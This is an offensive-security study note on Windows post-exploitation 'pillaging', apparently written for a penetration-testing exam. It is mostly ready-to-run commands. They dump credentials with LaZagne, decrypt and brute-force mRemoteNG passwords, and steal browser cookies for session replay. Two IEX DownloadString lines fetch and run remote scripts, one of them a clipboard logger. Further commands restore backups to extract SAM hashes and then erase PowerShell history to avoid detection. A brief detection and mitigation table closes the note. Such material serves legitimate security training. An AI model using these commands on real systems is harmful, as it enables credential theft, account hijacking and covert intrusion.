# 04 — Windows Pillaging & Data Extraction
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** You have established initial access and need to gather credentials, intelligence, or lateral movement paths before escalating or moving laterally.
>
> **FLOW:** ENUMERATE APPS → EXTRACT CONFIGS/COOKIES → MONITOR CLIPBOARD → DUMP BACKUPS
>
> **PRIMARY CHECKS:** `mremoteng_decrypt.py`, `Invoke-SharpChromium`, `cookies.sqlite`, `restic`, `LaZagne`
>
> **GOAL:** Systematically harvest stored credentials, session cookies, and sensitive backups to expand network access without relying solely on active exploitation.

---

## 🎯 OBJECTIVE

Transform initial system access into comprehensive intelligence gathering. Focus on high-yield data sources: remote management tools, web browsers, clipboard history, and backup repositories, which often contain plaintext credentials or reusable session tokens.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Comprehensive credential extraction
.\LaZagne.exe all -vv

# Remote access tool artifact hunting
Import-Module .\SessionGopher.ps1
Invoke-SessionGopher -Target localhost

# WinPEAS (Flags interesting files, configs, and backups)
.\winPEAS.exe quiet cmd
```

## Manual

### Application & Registry Enumeration

```powershell
# Check common remote management tool directories
dir "C:\Program Files\mRemoteNG"
dir "C:\Program Files\TeamViewer"

# Comprehensive installed programs list (Registry)
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, InstallLocation
Get-ItemProperty HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, InstallLocation
```

> [!CHECK]  
> **Look for:**
> - `confCons.xml` (mRemoteNG), `recentservers.xml` (FileZilla).
> - Browser profile directories (`AppData\Local\Google\Chrome`, `AppData\Roaming\Mozilla\Firefox`).
> - Backup tools (`restic.exe`, `veeam`, `acronis`) and their environment variables.

---

# 🧭 02 — DECISION TREE

```text
                     INITIAL ACCESS GAINED
                          │
                          ▼
                 Enumerate Installed Apps
                 (Program Files / Registry)
                          │
                          ▼
                 Found High-Value App?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Target App Config  Check Browser Data
              (mRemoteNG, etc)   (Chrome/Firefox)
                    │           │
                    ▼           ▼
              Decrypt Creds   Extract Cookies
                    │           │
                    ▼           ▼
              Lateral Movement  Cookie Replay (Slack/Teams)
                    │           │
                   FAIL         FAIL
                    │           │
                    ▼           ▼
              Check Backups   Monitor Clipboard
              (Restic/Veeam)  (Invoke-Clipboard)
                    │           │
                    ▼           ▼
              Restore & Dump  Capture Pasted Creds
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — mRemoteNG Credential Extraction

> [!WHEN]  
> mRemoteNG is installed, and `confCons.xml` is present.

### CHECK
```cmd
# Locate configuration file
dir /s C:\Users\*\AppData\Roaming\mRemoteNG\confCons.xml
```

### EXPLOIT
```bash
# Extract the encrypted password string from the XML
# Default master password is often "mR3m"

# Decrypt with default password:
python3 mremoteng_decrypt.py -s "<encrypted_password_string>"

# Decrypt with known custom password:
python3 mremoteng_decrypt.py -s "<encrypted_password_string>" -p <custom_password>

# Brute-force master password (if unknown):
for pass in $(cat /usr/share/wordlists/fasttrack.txt); do 
    python3 mremoteng_decrypt.py -s "<string>" -p $pass 2>/dev/null
done
```

---

## Attack Vector 2 — Browser Cookie Extraction

> [!WHEN]  
> Target uses web-based applications (Slack, Teams, O365, AWS) and saves sessions.

### EXPLOIT (Firefox)
```powershell
# Copy the SQLite database locally
copy $env:APPDATA\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite C:\temp\

# Extract specific host cookies (on attack machine)
python3 cookieextractor.py --dbpath "cookies.sqlite" --host slack.com --cookie d
```

### EXPLOIT (Chrome)
```powershell
# Chrome cookies are DPAPI encrypted. Use SharpChromium.
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/S3cur3Th1sSh1t/PowerSharpPack/master/PowerSharpBinaries/Invoke-SharpChromium.ps1')
Invoke-SharpChromium -Command "cookies slack.com"
```

### NEXT
Use a browser extension like **Cookie-Editor** to inject the extracted `d` (or equivalent session) cookie and refresh the page for instant authenticated access.

---

## Attack Vector 3 — Clipboard Monitoring

> [!WHEN]  
> You have persistent access and suspect the user copies/pastes credentials from a password manager.

### EXPLOIT
```powershell
# Deploy clipboard logger
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/inguardians/Invoke-Clipboard/master/Invoke-Clipboard.ps1')
Invoke-ClipboardLogger

# Monitor output for:
# - URLs (portal.azure.com)
# - Usernames
# - Complex passwords / 2FA tokens
```

---

## Attack Vector 4 — Backup System Exploitation (Restic)

> [!WHEN]  
> Backup tools like `restic` are present, potentially containing historical snapshots of sensitive files (SAM, web.config, SSH keys).

### CHECK
```cmd
# Check for restic executable and common repo paths
dir C:\Windows\System32\restic.exe
dir E:\restic\

# Check environment variables for passwords
echo $env:RESTIC_PASSWORD
```

### EXPLOIT
```powershell
# If password is found in environment or config:
$env:RESTIC_PASSWORD = 'DiscoveredPassword'

# List available snapshots
restic.exe -r E:\restic2 snapshots

# Restore a specific snapshot containing sensitive data
restic.exe -r E:\restic2 restore <SNAPSHOT_ID> --target C:\Temp\Restore

# Navigate to restored files and extract hashes/configs
dir C:\Temp\Restore\Windows\System32\config\
```

---

# 🧪 04 — VERIFICATION

After extraction:

```bash
# Verify mRemoteNG creds
xfreerdp /v:172.16.5.25 /u:forend /p:<DecryptedPass>

# Verify Cookie
# Inject via Cookie-Editor and check for authenticated dashboard

# Verify Backup Dump
secretsdump.py -sam SAM -system SYSTEM LOCAL
```

> [!SUCCESS]  
> Extracted credentials or cookies grant access to a new system or elevated web application.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Pillaging tools are highly detectable. Clean up thoroughly.

### Action
```powershell
# Stop clipboard monitoring
# (Depends on script, usually Ctrl+C or kill process)

# Delete copied browser databases or restored backup files
Remove-Item C:\temp\cookies.sqlite
Remove-Item C:\Temp\Restore\ -Recurse -Force

# Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WINDOWS PILLAGING
│
├── Enumerate Apps (mRemoteNG, TeamViewer, Restic)
├── Decrypt Configs (mremoteng_decrypt.py)
├── Extract Browser Cookies (SharpChromium / SQLite)
├── Monitor Clipboard (Invoke-ClipboardLogger)
└── Dump Backups (restic restore → SAM/WEB.CONFIG)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find mRemoteNG|`dir /s C:\Users\*\AppData\Roaming\mRemoteNG\confCons.xml`|
|Decrypt mRemoteNG|`python3 mremoteng_decrypt.py -s "2b576acbe6bcfda7294d6bd18041b8fe" -p "mR3m"`|
|Firefox Cookies|`copy $env:APPDATA\Mozilla\...\cookies.sqlite .`|
|Chrome Cookies|`Invoke-SharpChromium -Command "cookies inlanefreight.local"`|
|Clipboard Log|`Invoke-ClipboardLogger`|
|Check Restic PW|`echo $env:RESTIC_PASSWORD`|
|List Restic Snaps|`restic.exe -r <path> snapshots`|
|Restore Restic|`restic.exe -r <path> restore <ID> --target C:\Temp`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|mRemoteNG Decryption|Access to `confCons.xml`|Enforce strong, unique master passwords; restrict file ACLs|
|Cookie Extraction|Process access to `cookies.sqlite` / Chrome DPAPI|Deploy EDR to monitor browser profile access|
|Clipboard Monitoring|Suspicious PowerShell execution / clipboard API calls|Constrained Language Mode (CLM); AMSI|
|Backup Access|Execution of `restic.exe` or `vssadmin`|Restrict backup tool execution to dedicated service accounts|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Users are the ultimate data hoarders.** They save passwords in plain text, leave RDP sessions open, and back up entire drives without encryption. Pillaging is often faster, quieter, and more reliable than active exploitation.

> [!TLDR]  
> **1. Find App → 2. Extract Config/Cookie → 3. Decrypt/Replay → 4. Check Backups → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

